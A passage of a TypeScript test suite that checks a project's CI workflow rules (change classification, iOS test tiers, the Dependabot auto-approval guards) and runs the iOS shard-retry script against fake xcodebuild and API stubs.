    expect(chromium).toContain('name: app-build')
    expect(chromium.match(/\n {4}needs: (.+)/)?.[1]).toBe('[changes, build, backend-images]')
  })

  // desktop-e2e.yml is gone: its chromium tier moved into ci.yml above. The
  // consolidation is the fix for (b) below — there is no longer a second
  // workflow file whose edits could skip the jobs it defines — so this pins
  // the file's absence rather than leaving a dead rail that reads as green.
  it('desktop-e2e.yml no longer exists — its tier is ci.yml\'s `desktop-e2e` job', () => {
    expect(trackedFiles()).not.toContain('.github/workflows/desktop-e2e.yml')
    expect(jobBlock(ciYaml(), 'desktop-e2e')).toContain('--project=bootstrap --project=chromium')
  })

  // `desktop-e2e` is only a real gate if `ci-status` fails on it. desktop-e2e.yml
  // was never a required check and nothing aggregated it; folding it in here is
  // what makes a chromium failure block the merge (the #664 follow-up).
  it('ci-status needs `desktop-e2e` and fails on it', () => {
    const block = jobBlock(ciYaml(), 'ci-status')
    expect(block).toMatch(/\n {4}needs: \[[^\]]*\bdesktop-e2e\b[^\]]*\]/)
    expect(block).toContain('check_job "desktop-e2e" "${{ needs.desktop-e2e.result }}"')
  })

  /**
   * The same property as the ci.yml table above, for jobs in any workflow —
   * evaluated through `runsIn`, so a flag the workflow's `changes` job never
   * exports reads as '' exactly as it does on a runner.
   *  (a) a server-only change runs the chromium tier — #1160 changed only
   *      apps/worker/** and src/server/index.ts and E2E (Linux) skipped while
   *      ci.yml's `e2e` ran;
   *  (b) editing the workflow that defines a job runs that job — #910 changed
   *      only desktop-e2e.yml and merged without ever running them. ci.yml is
   *      in SHARED_DEPS_RE, so with the job living here this holds by
   *      construction;
   *  (c) a .claude/agents/** change runs backend-unit, where the fleet tests
   *      that parse the agent fragments live — #981 changed only
   *      .claude/agents/*.md and backend-unit skipped.
   */
  it.each([
    ['ci.yml', 'desktop-e2e', 'apps/worker/app.ts'],
    ['ci.yml', 'desktop-e2e', 'src/server/index.ts'],
    ['ci.yml', 'desktop-e2e', '.github/workflows/ci.yml'],
    ['ci.yml', 'e2e', '.github/workflows/ci.yml'],
    ['ci.yml', 'backend-unit', '.claude/agents/fragments/backend-supervisor.md.source'],
    ['ci.yml', 'backend-unit', '.claude/agents/backend-supervisor.md'],
    ['ci.yml', 'backend-unit', '.claude/agents/build-agents.sh'],
  ])('%s "%s" runs when "%s" changes alone', (wf, job, file) => {
    const outputs = classify([file])
    expect(runsIn(wf, job, outputs), `expected ${wf} "${job}" to RUN when only "${file}" changes; outputs=${JSON.stringify(outputs)}`).toBe(true)
  })

  // (c)'s mechanism, stated directly: an agents change is fleet input, so it
  // sets `orchestrator`. `docs_only` deliberately stays true for the .md files
  // — its one consumer, crypto-guardrails, cannot observe them — so the job
  // decision rests on `orchestrator` alone and must not regress to "no flag".
  it.each([
    ['.claude/agents/fragments/backend-supervisor.md.source'],
    ['.claude/agents/backend-supervisor.md'],
  ])('"%s" alone sets orchestrator', (file) => {
    expect(classify([file]).orchestrator, file).toBe('true')
  })

  // An `if:` that names a flag its own `changes` job does not export compares
  // '' to 'true' and skips forever, while every script-level check stays green.
  // desktop-e2e.yml exported only `desktop`, so gating it on `backend` alone
  // would have shipped as a silent no-op — the near-miss this rail is for.
  //
  // The workflow list is DERIVED, not written down: every workflow that
  // references `needs.changes.outputs.*` must have a `changes` job declaring
  // every flag it names. A workflow with no such reference (ios-e2e.yml today
  // — #1420/#1428 removed its filter, so ci.yml gates the `uses:` call
  // instead) has nothing to check and is correctly out of scope, while one
  // that GAINS a reference is pulled in automatically.
  it('every needs.changes.outputs.* flag any workflow references is declared by that workflow\'s changes job', () => {
    const dir = join(process.cwd(), '.github', 'workflows')
    const gated = readdirSync(dir)
      .filter((f) => f.endsWith('.yml') || f.endsWith('.yaml'))
      .map((f) => [f, workflowText(f)] as const)
      .filter(([, text]) => /needs\.changes\.outputs\./.test(text))
    // ci.yml is the one workflow that must always be in this set; if the
    // derivation ever returns nothing, the rail would pass vacuously.
    expect(gated.map(([f]) => f), 'no workflow references needs.changes.outputs.* — this rail would pass vacuously').toContain('ci.yml')
    for (const [wf, text] of gated) {
      const declared = declaredOutputs(text)
      expect(declared, `${wf} gates on needs.changes.outputs.* but has no "changes" job to declare them`).toBeDefined()
      expect((declared as Set<string>).size, `${wf}: its changes job declares no outputs`).toBeGreaterThan(0)
      const referenced = new Set([...text.matchAll(/needs\.changes\.outputs\.([a-z_]+)/g)].map((m) => m[1] as string))
      expect(referenced.size).toBeGreaterThan(0)
      for (const flag of referenced) {
        expect((declared as Set<string>).has(flag), `${wf} gates on needs.changes.outputs.${flag}, which its changes job never exports`).toBe(true)
      }
    }
  })

  it('the changes job diffs against the PR base and the QUEUE TARGET, not HEAD^ and not the group base', () => {
    const block = jobBlock(ciYaml(), 'changes')
    expect(block).toContain('github.event.pull_request.base.sha')
    // #1594: `merge_group.base_sha` is the PREVIOUS queue entry's head, so
    // for any entry but the first it already contains the earlier entries'
    // files — and platform detection against it filters away the suites
    // those files require while the group still lands them. The right base
    // is the branch the group lands ON (`base_ref`). This assertion is the
    // inverse of what it used to say, deliberately: it used to require the
    // defect.
    expect(block).toContain('github.event.merge_group.base_ref')
    expect(block, 'the changes job must not diff platform scope against the group base')
      .not.toContain('github.event.merge_group.base_sha }}')
    // `lint` is the opposite case and keeps base_sha: eslint's verdict is
    // per file, so every entry's own group lints exactly its own files.
    expect(jobBlock(ciYaml(), 'lint')).toContain('github.event.merge_group.base_sha')
  })

  // #664's original point: ONE copy of the path map. It used to be stated as
  // "each of these three workflows calls the script", which three workflows
  // satisfied with a comment mentioning the filename. Both of the other two
  // have since lost their own `changes` job — ios-e2e.yml to #1420/#1428,
  // desktop-e2e.yml to the consolidation above — so the property worth
  // pinning is the stronger one: the classifier is only ever EXECUTED, never
  // re-derived. ci.yml is its owner; main-canary.yml's `gate` job (#3799) is the
  // one other caller, because "skip the scheduled canary when nothing the
  // queue's desktop scope covers has changed" is the same question and must not
  // get its own path list (its old `paths-ignore` was exactly that second copy,
  // and had drifted: it ran on CI-tooling-only pushes the queue skips). A third
  // caller, or any copy of the map, fails here.
  it('only ci.yml and the main-canary gate execute the shared classification script — no second copy of the path map', () => {
    const dir = join(process.cwd(), '.github', 'workflows')
    const callers = readdirSync(dir)
      .filter((f) => f.endsWith('.yml') || f.endsWith('.yaml'))
      .filter((f) => /bash \.github\/scripts\/detect-changed-platforms\.sh/.test(workflowText(f)))
    expect(callers).toEqual(['ci.yml', 'main-canary.yml'])
  })

  /**
   * The iOS TIER (#1225 made ios-e2e a required check; the tier landed after).
   * `ios` stays a blast-radius flag — true for every SHARED_DEPS_RE hit — and
   * the tier only decides HOW MUCH of the suite runs. These rails exist because
   * the failure mode is silent: a tier that wrongly says `smoke`, or a default
   * that resolves to `smoke`, shrinks a merge gate without turning it red.
   */
  it.each([
    ['apps/ios/Sources/App.swift', 'full'],
    ['apps/ios/Tests/UI/AuthFlowUITests.swift', 'full'],
    ['packages/crypto/src/lib.rs', 'full'],
    ['packages/protocol/schemas/foo.ts', 'full'],
    ['packages/i18n/locales/en.json', 'full'],
    ['.github/workflows/ci.yml', 'full'],
    ['.github/workflows/ios-e2e.yml', 'full'],
    ['.github/scripts/detect-changed-platforms.sh', 'full'],
    // Shared scripts/ files (the server image's migrator, and anything the
    // classifier has not been told about) reach iOS; tooling does not (#3888).
    ['scripts/run-migrations.ts', 'smoke'],
    ['scripts/a-new-script.sh', 'smoke'],
    ['scripts/supervisors.sh', 'none'],
    ['package.json', 'smoke'],
    ['tsconfig.json', 'smoke'],
    ['vitest.newsuite.config.ts', 'smoke'],
    ['vitest.orchestrator.config.ts', 'none'],
    ['apps/worker/routes/foo.ts', 'none'],
    ['README.md', 'none'],
  ])('"%s" alone earns iOS tier "%s"', (file, tier) => {
    const outputs = classify([file as string])
    expect(outputs['ios_tier'], `outputs=${JSON.stringify(outputs)}`).toBe(tier)
    // The tier never contradicts the flag the job's `if:` actually gates on.
    expect(outputs['ios']).toBe(tier === 'none' ? 'false' : 'true')
  })

  it('a full-tier file anywhere in the diff wins over smoke-tier files', () => {
    expect(classify(['scripts/run-migrations.ts', 'apps/ios/Sources/App.swift'])['ios_tier']).toBe('full')
    expect(classify(['apps/ios/Sources/App.swift', 'scripts/run-migrations.ts'])['ios_tier']).toBe('full')
  })

  it('ci.yml hands ios-e2e.yml the tier the script chose, and gates on `ios`, not on the tier', () => {
    const block = jobBlock(ciYaml(), 'ios-e2e')
    expect(block, 'ci.yml does not pass ios_tier through').toContain('needs.changes.outputs.ios_tier')
    expect(jobLevelIf(block), 'ios-e2e must run whenever iOS is reachable at all')
      .toContain("needs.changes.outputs.ios == 'true'")
  })

  it('ios-e2e.yml defaults its tier to full — an unset or unknown tier must never narrow the gate', () => {
    const yaml = readFileSync(join(process.cwd(), '.github', 'workflows', 'ios-e2e.yml'), 'utf8')
    // Assert the default on the `workflow_call` input SPECIFICALLY — that is
    // the one ci.yml uses. A bare `toContain('default: full')` is satisfied by
    // the unrelated workflow_dispatch input and passes while workflow_call
    // silently defaults to smoke (verified: that injection went undetected).
    // Same string-slicing convention the rails above use, rather than pulling
    // in a YAML parser: take the `  workflow_call:` block up to the next
    // two-space key, then that block's `tier:` input up to the next input.
    const callBlock = yaml.match(/\n {2}workflow_call:\n((?: {4,}.*\n|\n)*)/)?.[1] ?? ''
    expect(callBlock, 'ios-e2e.yml has no workflow_call block').not.toBe('')
    const tierBlock = callBlock.match(/\n? {6}tier:\n((?: {8,}.*\n|\n)*)/)?.[1] ?? ''
    expect(tierBlock, 'workflow_call declares no `tier` input').not.toBe('')
    expect(tierBlock, 'the workflow_call tier default must be full').toMatch(/^ {8}default: full$/m)
    // Only the literal string `smoke` may select the reduced matrix or --only-smoke.
    expect(yaml).toMatch(/inputs\.tier == 'smoke'/)
    expect(yaml).toContain('if [ "$IOS_TIER" = "smoke" ]; then extra+=(--only-smoke); fi')
  })

  it('the smoke tier is a declared whitelist that still covers the day-one flows', () => {
    const list = readFileSync(join(process.cwd(), 'apps', 'ios', 'Tests', 'UI', 'ci-smoke.txt'), 'utf8')
    const classes = list.split('\n')
      .map((l) => l.trim())
      .filter((l) => l && !l.startsWith('#'))
      .map((l) => l.split(/\s+/)[0])
    for (const required of ['AuthFlowUITests', 'ActiveCallUITests', 'NoteFlowUITests', 'ShiftFlowUITests']) {
      expect(classes, `smoke tier must cover ${required} — onboarding, calls, notes and shifts are the day-one flows`)
        .toContain(required)
    }
  })

  /**
   * Dependabot auto-approval. The approval itself merges nothing — all five
   * required contexts and strict-up-to-date still gate the merge — so these
   * rails guard the two things that WOULD matter: that the approver cannot be
   * rewritten by the PR it is approving, and that it waits for `fleet/review`
   * (which is what keeps a `.github/workflows/` bump, Tier 2 via
   * HIGH_IMPACT_PATHS, from sailing through unreviewed).
   */
  const autoApproveYaml = (): string =>
    readFileSync(join(process.cwd(), '.github', 'workflows', 'dependabot-auto-approve.yml'), 'utf8')

  it('the Dependabot approver runs from the base branch, never the PR it is approving', () => {
    const yaml = autoApproveYaml()
    const onBlock = yaml.split(/\njobs:\n/)[0] ?? ''
    expect(onBlock, 'must trigger on workflow_run — every open Dependabot PR edits .github/workflows/, so a pull_request trigger would let a bump rewrite its own approver')
      .toContain('workflow_run:')
    expect(onBlock, 'a pull_request trigger would run the PR\'s own copy of this file')
      .not.toMatch(/\n {2}pull_request(_target)?:/)
  })

  it('the Dependabot approver approves only Dependabot PRs', () => {
    expect(autoApproveYaml(), 'missing the author guard').toContain('dependabot[bot]')
  })

  it('the Dependabot approver judges the LATEST COMPLETED fleet/review, not an arbitrary one', () => {
    // A head commit routinely carries several fleet/review runs (every
    // re-request adds one). Taking [0] can read a stale PASS that a later
    // FAIL supersedes — the same hazard fleet-review.yml's queue check
    // already guards with sort_by(.completed_at)|last.
    const yaml = autoApproveYaml()
    expect(yaml, 'must sort by completed_at and take the last, not index [0]')
      .toMatch(/sort_by\(\.completed_at\)/)
    expect(yaml, 'must filter to completed runs before judging').toMatch(/status == "completed"/)
    const runLines = yaml.split('\n').filter((l) => !l.trim().startsWith('#'))
    expect(runLines.join('\n'), 'indexing [0] into the check-run list is the stale-verdict bug')
      .not.toMatch(/select\(\.name == "fleet\/review"\)\]\[0\]/)
  })

  it('the Dependabot approver waits for a green fleet/review', () => {
    const yaml = autoApproveYaml()
    expect(yaml, 'must read the fleet/review check').toContain('fleet/review')
    // The guard must compare against success specifically — "not failure"
    // would treat an ABSENT review (the normal state of an unreviewed Tier 2
    // bump) as permission to approve.
    expect(yaml, 'must require fleet/review == success, not merely "not failed"')
      .toMatch(/"\$review" != "success"/)
  })

  it('the Dependabot approver only approves — enabling auto-merge lives in dependabot-automerge.yml', () => {
    // Operator ruling 2026-10-30: Dependabot PRs auto-merge once they pass.
    // The approval and the auto-merge request are separate workflows so the
    // approver stays a pure approver and the author-gated merge request has
    // one home, pinned by dependabot-automerge.test.ts.
    const yaml = autoApproveYaml()
    const runLines = yaml.split('\n').filter((l) => !l.trim().startsWith('#'))
    expect(runLines.join('\n'), 'enabling auto-merge belongs in dependabot-automerge.yml')
      .not.toMatch(/gh pr merge/)
  })

  it('the Dependabot approver uses the collaborator PAT — github-actions[bot] cannot satisfy the unattributed-changes rule', () => {
    const yaml = autoApproveYaml()
    expect(yaml).toContain('secrets.RELEASE_BOT_TOKEN')
    expect(yaml, 'GITHUB_TOKEN as GH_TOKEN would post an approval that does not count')
      .not.toMatch(/GH_TOKEN:\s*\$\{\{\s*secrets\.GITHUB_TOKEN/)
  })

  // Inherited from desktop-e2e.yml, which this now covers in its place: a
  // workflow-level `paths:` filter means the workflow never triggers at all
  // on a PR it does not match, and a required check whose workflow never
  // triggers never reports — the PR becomes unmergeable rather than green
  // (#664). ci.yml owns every required context in the ruleset's aggregate
  // (`ci-status`), so the platform decision must stay a job-level `if:`,
  // which reports `skipped`, and never become an `on.pull_request.paths:`
  // list.
  it('ci.yml carries no workflow-level pull_request paths: filter — that shape breaks a required check', () => {
    const onBlock = ciYaml().split(/\njobs:\n/)[0] ?? ''
    const pullRequestBlock = onBlock.match(/\n {2}pull_request:\n((?:\n| {4,}.*\n)*)/)?.[0] ?? '\n  pull_request:\n'
    expect(pullRequestBlock).not.toContain('paths:')
    expect(onBlock, 'ci.yml must still trigger on every pull request').toMatch(/\n {2}pull_request:/)
  })
})

/**
 * #2403: an iOS `ui` shard that launched ZERO tests is retried; one that ran any
 * test is not. Six merge-queue ejections in a day were hosted shards where
 * xcodebuild exited 65 before a test started (`xctrunner` unknown to FrontBoard)
 * while both Mac shards passed. 65 is also what a real failing XCUITest returns,
 * so the retry must key on the test output and never on the exit code — a retry
 * on 65 alone would re-run, and could hide, a genuine failure.
 *
 * This runs the workflow step's actual script against a fake `xcodebuild`, so it
 * pins behaviour rather than text: editing the condition back to "any non-zero
 * exit" turns the first scenario red.
 */
describe('rail: an iOS ui shard is retried only when it executed zero tests (#2403)', () => {
  const STEP_NAME = 'Run XCUITests (shard ${{ matrix.shard }})'

  // The Actions API, served from a directory, so the step's REAL sibling lookup
  // (python urllib against GITHUB_API_URL) runs rather than a stub of it. A
  // separate process: runStep blocks this one in spawnSync.
  let api: ChildProcess | undefined
  let apiRoot = ''
  let apiUrl = ''
  let runSeq = 0
  beforeAll(async () => {
    apiRoot = realpathSync(mkdtempSync(join(tmpdir(), 'ios-shard-api-')))
    api = spawn('python3', ['-I', '-u', '-m', 'http.server', '0', '--bind', '127.0.0.1', '--directory', apiRoot], { stdio: ['ignore', 'pipe', 'ignore'] })
    apiUrl = await new Promise<string>((resolve, reject) => {
      const timer = setTimeout(() => reject(new Error('the fake Actions API did not start')), 10_000)
      api?.stdout?.on('data', (d: Buffer) => {
        const m = /port (\d+)/.exec(d.toString())
        if (m) { clearTimeout(timer); resolve(`http://127.0.0.1:${m[1]}`) }
      })
    })
  })
  afterAll(() => { api?.kill(); rmSync(apiRoot, { recursive: true, force: true }) })

  /** `NAME: "value"` lines of the XCUITest step's `env:` block, so the harness runs with the workflow's own bounds. */
  function stepEnv(): Record<string, string> {
    const lines = readFileSync(join(process.cwd(), '.github', 'workflows', 'ios-e2e.yml'), 'utf8').split('\n')
    const at = lines.findIndex((l) => l.trim() === `- name: ${STEP_NAME}`)
    const end = lines.findIndex((l, i) => i > at && l.trim() === 'run: |')
    const env: Record<string, string> = {}
    for (const l of lines.slice(at, end)) {
      const m = /^\s+([A-Z_]+): "?([^"#]*?)"?\s*(?:#.*)?$/.exec(l)
      if (m?.[1] && m[2] !== undefined && !m[2].includes('${{')) env[m[1]] = m[2]
    }
    return env
  }

  /** What the other shards of the run concluded: [shard index, status, conclusion]. */
  type Sibling = [number, 'completed' | 'in_progress', 'success' | 'failure' | 'skipped' | 'cancelled' | null]
  const jobList = (siblings: Sibling[], own = true) => JSON.stringify({
    jobs: [
      { name: 'ios-e2e / build (mac)', status: 'completed', conclusion: 'success' },
      { name: 'android-e2e (0)', status: 'completed', conclusion: 'success' },
      ...(own ? [{ name: 'ios-e2e / ui (1)', status: 'in_progress', conclusion: null }] : []),
      ...siblings.map(([n, status, conclusion]) => ({ name: `ios-e2e / ui (${n})`, status, conclusion })),
    ],
  })
  /** Every sibling finished red: no evidence. The default, so a test that does not mention siblings sees today's behaviour. */
  const ALL_RED: Sibling[] = [[0, 'completed', 'failure'], [2, 'completed', 'failure'], [3, 'completed', 'failure']]
  const ONE_GREEN: Sibling[] = [[0, 'completed', 'success'], [2, 'completed', 'failure'], [3, 'in_progress', null]]

  /** The step's `run:` script, de-indented, with its few expressions filled in. */
  function stepScript(root: string): string {
    const lines = readFileSync(join(process.cwd(), '.github', 'workflows', 'ios-e2e.yml'), 'utf8').split('\n')
    const at = lines.findIndex((l) => l.trim() === `- name: ${STEP_NAME}`)
    if (at === -1) throw new Error(`ios-e2e.yml has no step "${STEP_NAME}"`)
    const run = lines.findIndex((l, i) => i > at && l.trim() === 'run: |')
    if (run === -1) throw new Error('the XCUITest step has no `run: |` script')
    const body: string[] = []
    for (const l of lines.slice(run + 1)) {
      if (l.trim() !== '' && !l.startsWith(' '.repeat(10))) break
      body.push(l.slice(10))
    }
    const script = body.join('\n')
      .replaceAll('${{ runner.temp }}', root)
      .replaceAll('${{ matrix.shard }}', '1')
      .replaceAll('${{ steps.sim.outputs.udid }}', 'FAKE-UDID')
    expect(script, 'the step uses an expression this harness does not fill in').not.toContain('${{')
    return script
  }

  type Outcome = 'zero' | 'fail' | 'pass' | 'assert' | 'many' | 'infra' | 'snapshot' | 'mixed' | 'passA'

  /** Runs the step with a fake xcodebuild whose Nth call behaves as outcomes[N-1]. */
  function runStep(outcomes: Outcome[], opts: {
    keepLog?: boolean
    /** The sibling shards' state when the step looks. */
    siblings?: Sibling[]
    /** Replace the job list wholesale (e.g. one without this shard's own job). */
    rawJobs?: string
    /** After the Nth `sleep`, the job list becomes this (a sibling finishing while the step waits). */
    laterSiblings?: Array<[number, Sibling[]]>
    noToken?: boolean
    /** Overrides of the step's own env (its bounds). */
    env?: Record<string, string>
  } = {}) {
    const root = realpathSync(mkdtempSync(join(tmpdir(), 'ios-shard-retry-')))
    const runId = String(++runSeq)
    const jobsDir = join(apiRoot, 'repos', 'o', 'r', 'actions', 'runs', runId, 'attempts', '1')
    mkdirSync(jobsDir, { recursive: true })
    writeFileSync(join(jobsDir, 'jobs'), opts.rawJobs ?? jobList(opts.siblings ?? ALL_RED))
    for (const [n, sib] of opts.laterSiblings ?? []) writeFileSync(join(jobsDir, `after-${n}`), jobList(sib))
    try {
      const bin = join(root, 'bin')
      mkdirSync(bin)
      mkdirSync(join(root, 'llamenos-build', 'Build', 'Products'), { recursive: true })
      writeFileSync(join(root, 'llamenos-build', 'Build', 'Products', 'x.xctestrun'), '')
      writeFileSync(join(root, 'shard-args.txt'), '-only-testing:LlamenosUITests/SomeUITests -only-testing:LlamenosUITests/OtherUITests\n')
      writeFileSync(join(root, 'outcomes'), outcomes.join('\n') + '\n')
      const tool = (name: string, body: string) => {
        writeFileSync(join(bin, name), `#!/bin/bash\n${body}\n`)
        chmodSync(join(bin, name), 0o755)
      }
      tool('curl', 'exit 0')
      tool('sleep', `echo "$1" >> "${root}/sleeps"; n=$(wc -l < "${root}/sleeps" | tr -d ' ')
[ -f "${jobsDir}/after-$n" ] && cp "${jobsDir}/after-$n" "${jobsDir}/jobs"; exit 0`)
      tool('xcodebuild', `
n=$(( $(cat "${root}/calls" 2>/dev/null || echo 0) + 1 ))
echo "$n" > "${root}/calls"
printf '%s\\n' "$@" > "${root}/argv-$n"
outcome=$(sed -n "\${n}p" "${root}/outcomes")
while [ $# -gt 0 ]; do [ "$1" = "-resultBundlePath" ] && bundle="$2"; shift; done
mkdir "$bundle" || { echo "result bundle already exists"; exit 70; }
case "$outcome" in
  zero) echo "xctrunner unknown to FrontBoard"; echo "** TEST EXECUTE FAILED **"; exit 65 ;;
  fail) echo "Test Case '-[LlamenosUITests.SomeUITests testA]' started."
        echo "Test Case '-[LlamenosUITests.SomeUITests testA]' failed (3.0 seconds)."; exit 65 ;;
  pass) echo "Test Case '-[LlamenosUITests.SomeUITests testA]' started."
        echo "Test Case '-[LlamenosUITests.SomeUITests testA]' passed (3.0 seconds)."; exit 0 ;;
  passA) echo "Test Case '-[LlamenosUITests.SomeUITests testA]' started."
        echo "Test Case '-[LlamenosUITests.SomeUITests testA]' passed (4.0 seconds)."; exit 0 ;;
  assert) echo "Test Case '-[LlamenosUITests.SomeUITests testA]' started."
        echo "/src/SomeUITests.swift:42: error: -[LlamenosUITests.SomeUITests testA] : XCTAssertTrue failed - expected the banner"
        echo "Test Case '-[LlamenosUITests.SomeUITests testA]' failed (3.0 seconds)."
        printf 'Failing tests:\\n\\tSomeUITests.testA()\\n\\n** TEST EXECUTE FAILED **\\n'; exit 65 ;;
  many) for t in testA testB testC testD; do
          echo "Test Case '-[LlamenosUITests.SomeUITests $t]' started."
          echo "/src/SomeUITests.swift:42: error: -[LlamenosUITests.SomeUITests $t] : XCTAssertTrue failed - expected the banner"
          echo "Test Case '-[LlamenosUITests.SomeUITests $t]' failed (3.0 seconds)."
        done
        printf 'Failing tests:\\n\\tSomeUITests.testA()\\n\\tSomeUITests.testB()\\n\\tSomeUITests.testC()\\n\\tSomeUITests.testD()\\n\\n** TEST EXECUTE FAILED **\\n'; exit 65 ;;
  infra|snapshot|mixed)
        echo "Test Case '-[LlamenosUITests.SomeUITests testB]' started."
        echo "Test Case '-[LlamenosUITests.SomeUITests testB]' passed (1.0 seconds)."
        echo "Test Case '-[LlamenosUITests.SomeUITests testA]' started."
        if [ "$outcome" = snapshot ]; then
          echo "<unknown>:0: error: -[LlamenosUITests.SomeUITests testA] : Failed to get matching snapshots: Timed out while evaluating UI query."
        else
          echo "<unknown>:0: error: -[LlamenosUITests.SomeUITests testA] : Failed to get launch progress for <XCUIApplicationImpl: 0x1 org.llamenos.hotline>: Simulator device failed to launch"
        fi
        echo "Test Case '-[LlamenosUITests.SomeUITests testA]' failed (3.0 seconds)."
        if [ "$outcome" = mixed ]; then
          echo "Test Case '-[LlamenosUITests.SomeUITests testC]' started."
          echo "/src/SomeUITests.swift:77: error: -[LlamenosUITests.SomeUITests testC] : XCTAssertEqual failed: (\\"a\\") is not equal to (\\"b\\")"
          echo "Test Case '-[LlamenosUITests.SomeUITests testC]' failed (2.0 seconds)."
          printf 'Failing tests:\\n\\tSomeUITests.testA()\\n\\tSomeUITests.testC()\\n\\n** TEST EXECUTE FAILED **\\n'
        else
          printf 'Failing tests:\\n\\tSomeUITests.testA()\\n\\n** TEST EXECUTE FAILED **\\n'
        fi
        exit 65 ;;
esac
exit 99`)
      const r = spawnSync('bash', ['-e', '-c', stepScript(root)], {
        encoding: 'utf8',
        env: {
          PATH: `${bin}:${process.env.PATH ?? ''}`, RUNNER_TEMP: root, NATIVE_BACKEND_PORT: '1', SHARD: '1',
          RUNNER_NAME: 'hosted-runner', GITHUB_STEP_SUMMARY: join(root, 'summary'), GITHUB_WORKSPACE: process.cwd(),
          ...stepEnv(), GITHUB_API_URL: apiUrl, GITHUB_REPOSITORY: 'o/r', GITHUB_RUN_ID: runId, GITHUB_RUN_ATTEMPT: '1',
          GITHUB_TOKEN: opts.noToken ? '' : 'token', no_proxy: '127.0.0.1', NO_PROXY: '127.0.0.1', ...opts.env,
        },
      })
      const read = (f: string) => (existsSync(join(root, f)) ? readFileSync(join(root, f), 'utf8') : '')
      return {
        status: r.status, out: `${r.stdout}${r.stderr}`,
        calls: Number(read('calls').trim() || 0), sleeps: read('sleeps').trim().split('\n').filter(Boolean),
        log: read('xcodebuild-test.log'), discarded: read('xcodebuild-zero-test-attempts.log'),
        argv: read('argv-1').split('\n').slice(0, -1),
        argv2: read('argv-2').split('\n').slice(0, -1),
        report: opts.keepLog ? spawnSync('python3', ['apps/ios/scripts/ui-tests.py', 'report', join(root, 'xcodebuild-test.log')], { encoding: 'utf8' }) : undefined,
        summary: read('summary'), attempts1: read('xcodebuild-attempt1.log'), infraAttempts: read('xcodebuild-infra-retry-attempts.log'),
        root,
      }
    } finally {
      rmSync(root, { recursive: true, force: true })
    }
  }

  it('does NOT retry exit 65 when a test ran — a real failure keeps its exit code and runs once', () => {
    const r = runStep(['fail', 'pass'])
    expect(r.calls, 'a failing test must never be re-run').toBe(1)
    expect(r.status).toBe(65)
    expect(r.sleeps).toEqual([])
    expect(r.out).not.toContain('NOT THIS PR')
  })

  it('a shard that executes tests behaves exactly as before the retry: same argv, same output, same exit code', () => {
    const r = runStep(['fail'])
    // The invocation that existed before #2403 — word-splitting of shard-args.txt included —
    // plus a -derivedDataPath under RUNNER_TEMP: without one, every shard left a plist-less
    // ~/Library/Developer/Xcode/DerivedData entry of coverage .profraw on the internal volume.
    expect(r.argv).toEqual([
      'test-without-building',
      '-xctestrun', `${r.root}/llamenos-build/Build/Products/x.xctestrun`,
      '-derivedDataPath', `${r.root}/llamenos-test-derived-data`,
      '-destination', 'platform=iOS Simulator,id=FAKE-UDID',
      '-parallel-testing-enabled', 'NO',
      '-test-timeouts-enabled', 'YES',
      '-maximum-test-execution-time-allowance', '300',
      '-resultBundlePath', `${r.root}/ios-e2e-shard-1.xcresult`,
      '-only-testing:LlamenosUITests/SomeUITests',
      '-only-testing:LlamenosUITests/OtherUITests',
    ])
    const expected =
      "Test Case '-[LlamenosUITests.SomeUITests testA]' started.\n" +
      "Test Case '-[LlamenosUITests.SomeUITests testA]' failed (3.0 seconds).\n"
    // The hub poll earlier in the same script prints one line; after it, only xcodebuild's own output.
    // (A failure with no recorded issue message is classified genuine, and says so on one line.)
    const stripped = r.out.replace(/^hub reachable at .*\n/, '').replace(/^ios-e2e\/ui shard 1: failure is not an infrastructure signature.*\n/m, '')
    expect(stripped, 'the step prints xcodebuild output and nothing else').toBe(expected)
    expect(r.log, 'the log `report` parses is xcodebuild output verbatim').toBe(expected)
    expect(r.discarded).toBe('')
    expect(r.status).toBe(65)
  })

  it('does not retry a shard that passed', () => {
    const r = runStep(['pass'])
    expect([r.status, r.calls]).toEqual([0, 1])
  })

  it('retries a launch failure that executed zero tests, and a pass on the retry passes the shard', () => {
    const r = runStep(['zero', 'pass'])
    expect([r.status, r.calls]).toEqual([0, 2])
    expect(r.sleeps).toHaveLength(1)
    expect(r.out).toContain('::warning::')
    // report parses xcodebuild-test.log: it must hold the attempt that ran, not the discarded one.
    expect(r.log).toContain("Test Case '-[LlamenosUITests.SomeUITests testA]' passed")
    expect(r.log).not.toContain('TEST EXECUTE FAILED')
    expect(r.discarded, 'the discarded attempt stays available as evidence').toContain('xctrunner unknown to FrontBoard')
  })

  it('a retry that then runs a real failing test fails with that test\'s exit code and stops retrying', () => {
    const r = runStep(['zero', 'fail', 'pass'])
    expect([r.status, r.calls]).toEqual([65, 2])
  })

  it('fails loudly after three zero-test attempts, saying it is infrastructure and not the PR', () => {
    const r = runStep(['zero', 'zero', 'zero', 'pass'])
    expect([r.status, r.calls]).toEqual([65, 3])
    expect(r.out).toMatch(/::error::.*zero-tests-executed/)
    expect(r.out).toContain("THIS IS NOT A TEST FAILURE AND NOT THIS PR'S FAULT")
  })

  // ---- #2446: a shard that DID run tests, then lost some of them to the runner ----

  it('#2446: tests that failed ONLY with "Failed to get launch progress" are re-run alone, once, and a pass on the retry passes the shard', () => {
    const r = runStep(['infra', 'passA'])
    expect([r.status, r.calls]).toEqual([0, 2])
    expect(r.argv2.filter((a) => a.startsWith('-only-testing:'))).toEqual(['-only-testing:LlamenosUITests/SomeUITests/testA'])
    expect(r.out).toMatch(/::warning::INFRASTRUCTURE RETRY \(signature: launch-progress\): shard 1 attempt 1/)
    expect(r.out).toContain('PASSING AFTER AN INFRASTRUCTURE RETRY')
    expect(r.summary).toContain('infrastructure retry')
    expect(r.infraAttempts, 'attempt 1 stays on disk as evidence').toContain('Failed to get launch progress')
  })

  it('#2446: the log `ui-tests.py report` parses reflects the FINAL results — attempt 1 passes + the retried test, no leftover failure', () => {
    const r = runStep(['infra', 'passA'], { keepLog: true })
    const report = r.report
    if (!report) throw new Error('runStep did not run the report')
    expect(report.status, `report said:\n${report.stdout}${report.stderr}`).toBe(0)
    expect(report.stdout).toContain('2 test cases')
    expect(report.stdout).not.toMatch(/failed: \*\*1/)
  })

  it('#2446: the "Failed to get matching snapshots: Timed out" signature is retried too', () => {
    const r = runStep(['snapshot', 'passA'])
    expect([r.status, r.calls]).toEqual([0, 2])
    expect(r.out).toContain('signature: ui-snapshot-timeout')
  })

  it('#2446 BREAK-IT: a genuine assertion failure is NEVER retried and keeps its exit code', () => {
    const r = runStep(['assert', 'passA'])
    expect([r.status, r.calls]).toEqual([65, 1])
    expect(r.out).not.toContain('INFRASTRUCTURE RETRY')
  })

